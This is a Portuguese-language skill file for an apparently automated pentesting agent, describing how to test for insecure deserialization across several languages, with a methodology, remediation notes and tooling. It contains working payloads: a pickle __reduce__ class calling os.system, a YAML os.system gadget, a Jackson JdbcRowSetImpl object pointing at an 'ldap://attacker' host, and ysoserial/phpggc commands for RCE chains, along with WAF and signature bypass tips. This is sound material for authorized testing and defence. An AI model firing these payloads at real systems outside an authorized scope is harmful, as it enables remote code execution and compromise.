---
name: insecure-deserialization
description: Teste de deserialização insegura em Java, Python, PHP, .NET, Ruby e Node.js cobrindo gadget chains, confusão de tipos e validação segura
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
  origin: strix-agents/vulnerabilities/insecure_deserialization.md
---

# Insecure Deserialization

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Teste de deserialização insegura em Java, Python, PHP, .NET, Ruby e Node.js cobrindo gadget chains, confusão de tipos e validação segura

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Deserialização insegura entrega fluxos de bytes ou blobs estruturados controlados pelo atacante a funções nativas de unmarshal da linguagem, abrindo caminho para execução remota de código, bypass de autenticação e manipulação de lógica através de magic methods e gadget chains. Teste qualquer endpoint que aceite objetos serializados, blobs de sessão ou tokens binários opacos.

### Superfície de ataque

**Formatos**
- Java: serialização nativa Java, XStream, mappers JSON → objeto (Jackson, Fastjson), YAML (SnakeYAML)
- Python: `pickle`, `yaml.load` (inseguro), `marshal`, shelve
- PHP: `unserialize()`, desserialização de Phar
- .NET: `BinaryFormatter`, `Json.NET TypeNameHandling`, ViewState
- Ruby: `Marshal.load`, YAML.load
- Node.js: `node-serialize`, `unserialize.js` (menos comum; ver prototype_pollution para bugs de merge)

**Locais de entrada**
- Cookies, tokens de sessão, campos ocultos de formulário
- Parâmetros de API (`data`, `state`, `object`, blobs base64)
- Filas de mensagem, frames binários WebSocket, uploads de arquivo
- Entradas de cache, colunas de banco que guardam objetos serializados

### Reconhecimento

**Sinais de detecção**
- Blobs base64 começando com magic bytes:
  - Java: `ac ed 00 05` (hex `rO0` em base64)
  - PHP: prefixos `O:`, `a:`, `s:` depois de decodificar
  - .NET BinaryFormatter: começa com `00 01 00 00 00 ff ff ff ff`
- `Content-Type` com serialização binária ou customizada
- Indicadores de framework: apps Java com Spring, Struts, JSF; PHP com sessões Symfony

**Indicadores white-box**
```
pickle.loads    unserialize(    ObjectInputStream    BinaryFormatter
yaml.load       readObject(     TypeNameHandling    Marshal.load
```

### Vulnerabilidades principais

#### Desserialização Java

**Gadget chains**
- Commons Collections, Commons BeanUtils, Spring, Groovy, Rome, cadeias só de JDK (varia conforme o classpath)
- Ferramentas: ysoserial (apenas em teste autorizado), seleção manual de cadeia pelo classpath

**Fluxo de teste**
1. Confirme o sink de desserialização (param HTTP, cookie, RMI, JMX se exposto)
2. Faça fingerprint das versões de biblioteca por erros, headers ou libs empacotadas
3. Gere o payload de gadget para a cadeia disponível; espere callback DNS/HTTP ou execução de comando

**Jackson / tipagem em JSON**
```json
["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://attacker/o", "autoCommit":true}]
```
Quando `enableDefaultTyping` ou `@JsonTypeInfo` permite tipos escolhidos pelo atacante.

#### Python Pickle

Pickle executa código arbitrário durante o unpickling por design:
```python
import pickle, os, base64
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))
# base64 encode pickle.dumps(Exploit()) and send as cookie/param
```

**YAML**
```yaml
!!python/object/apply:os.system ['id']
```
Quando `yaml.load` é usado em vez de `yaml.safe_load`.

#### PHP unserialize()

**Injeção de objeto**
- Magic methods: `__wakeup`, `__destruct`, `__toString`, `__call`
- Cadeias POP através de classes de framework (Laravel, Symfony, plugins WordPress)

**Desserialização de Phar**
- Faça upload ou referencie o wrapper `phar://` disparando desserialização de metadados em operações de arquivo

#### Desserialização .NET

**BinaryFormatter / LosFormatter**
- Nunca é seguro com entrada não confiável; RCE total com gadget chains conhecidas (ysoserial.net)

**Json.NET**
```json
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework", ...}
```
Quando `TypeNameHandling` != `None`.

**ViewState**
- MAC desabilitado ou machine keys fracas → forje view state desserializado

#### Ruby Marshal

- `Marshal.load` sobre entrada do usuário → gadget chains em versões de Rails/Devise (depende do contexto)

### Técnicas avançadas

**Bypass de blob assinado**
- Se o HMAC/assinatura usa segredo fraco ou confusão de algoritmo, forje o payload serializado
- Remova a assinatura e teste caminhos de código sem verificação
- Length extension no MAC se aplicável (esquemas customizados antigos)

**Desserialização de segunda ordem**
- Armazene o blob serializado em perfil/importação; dispare na exportação do admin, no aquecimento de cache ou em job em lote

**Wrappers de compressão**
- Codificação aninhada gzip/base64 contornando inspeção ingênua de WAF

### Metodologia de teste

1. **Ache os sinks** - localize chamadas de decode/unmarshal sobre dados influenciados pelo usuário
2. **Confirme o formato** - magic bytes, stack traces de erro, fingerprint de framework
3. **Oracle seguro** - callback OAST DNS/HTTP ou sleep/ping antes do PoC completo de RCE
4. **Seleção de gadget** - case classpath/versão de runtime com as cadeias disponíveis
5. **PoC mínimo** - demonstre execução de código ou bypass crítico de lógica com o comando menos destrutivo
6. **Foco em sessão/cookie** - desserialize stores de sessão do servidor (Java, PHP) cedo

### Validação

1. Demonstre que um grafo de objetos controlado pelo atacante alcança sink perigoso (unmarshal/readObject)
2. Mostre o impacto: RCE (comando limitado), objeto de bypass de autenticação ou manipulação de campo de privilégio
3. Forneça o payload codificado e o ponto de injeção exato (nome do cookie, parâmetro, header)
4. Confirme em versão corrigida ou instância alternativa que o payload idêntico falha de forma segura
5. Documente biblioteca/versão e nomes de classe da gadget chain para remediação

### Falsos positivos

- Dados base64 são criptografados ou assinados com HMAC verificado antes da desserialização
- Apenas tipos primitivos são desserializados (schema com whitelist, sem tipos polimórficos)
- `pickle`/`Marshal` não é usado; JSON é parseado para dict sem instanciar objetos
- Desserialização em sandbox isolado sem primitivas de rede/execução (verifique a fundo)
- O erro menciona classe de serialização mas a entrada nunca chega ao unmarshal (caminho de código morto)

### Métodos de bypass

- Camadas de codificação: base64 → gzip → serialize
- Parâmetros alternativos que guardam a mesma sessão (`session`, `session_backup`, `state`)
- Troque content-type ou local do parâmetro (GET vs POST vs cookie)
- Confusão de tipos: array JSON vs objeto atingindo ramos diferentes do desserializador
- Smuggling Unicode/UTF-7 em strings serializadas PHP (contextos legados)

### Impacto

- Execução remota de código nos servidores de aplicação
- Bypass de autenticação via objetos de sessão forjados
- Escalada de privilégio manipulando campos de role/admin em classes desserializadas
- Comprometimento total da aplicação em stacks Java/PHP/.NET com bibliotecas de gadget conhecidas

### Dicas de especialista

1. Sempre faça fingerprint das versões antes de disparar ysoserial - cadeia errada é tempo e ruído perdidos
2. Comece com gadgets de callback DNS/HTTP antes de execução de comando em alvos parecidos com produção
3. Cheque cookies com nomes alternativos a `JSESSIONID`, `.ASPXAUTH`, `laravel_session`, tokens customizados
4. Em white-box, rastreie de `readObject`/`unserialize`/`pickle.loads` para trás até a origem
5. ViewState com MAC desligado ainda é comum em ASP.NET legado - teste cedo em apps `.aspx`

### Ferramental

A geração de payload é a ferramenta central do profissional aqui. O sandbox tem `git`/`python`/`go` e **interactsh-client** (OAST); adicione um JRE ou `php-cli` se precisar dos geradores Java/PHP.

| Ferramenta | Linguagem / formato | Uso |
|------|-------------------|-----|
| **ysoserial** (frohoff) | Java nativo | Payloads de gadget chain: `CommonsCollections1-7`, `Groovy1`, `Spring1/2` e `URLDNS` para um oracle DNS seguro sem execução. Precisa de JRE. |
| **phpggc** (ambionics) | PHP `unserialize` / Phar | Cadeias POP de framework (Laravel, Symfony, WordPress, Drupal, Monolog). Precisa de `php-cli`. |
| **ysoserial.net** | .NET `BinaryFormatter` / Json.NET | Payloads de gadget Windows/.NET. Precisa de .NET/mono - geralmente fora de escopo num sandbox Linux. |

```
# Java: prove the sink with a no-exec DNS oracle BEFORE any RCE chain
java -jar ysoserial.jar URLDNS "http://$(interactsh-client -json | jq -r .host)" | base64 -w0

# PHP: generate a Laravel POP chain (base64), fast path via a framework gadget
./phpggc -b Laravel/RCE9 system id
```

Confirme o sink com um callback (`URLDNS` / interactsh OAST) antes de disparar uma cadeia de execução de comando, e case a cadeia com a versão de biblioteca identificada no fingerprint - a cadeia errada só gera ruído.

### Resumo

Trate toda desserialização de dado não confiável como crítica. Padrões seguros usam validação de schema JSON sem polimorfismo de tipo, `yaml.safe_load`, tokens assinados e criptografados, ou nenhuma serialização customizada. Prove o impacto com callback ou execução limitada - não apenas com stack traces de erro.

## Evidência a capturar
- Requisição e resposta HTTP verbatim (par request/response do proxy),
- PoC mínimo executável e os passos exatos de reprodução,
- Resultado observado que prova o impacto (dado vazado, execução, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificação OWASP e evidência vinculada.
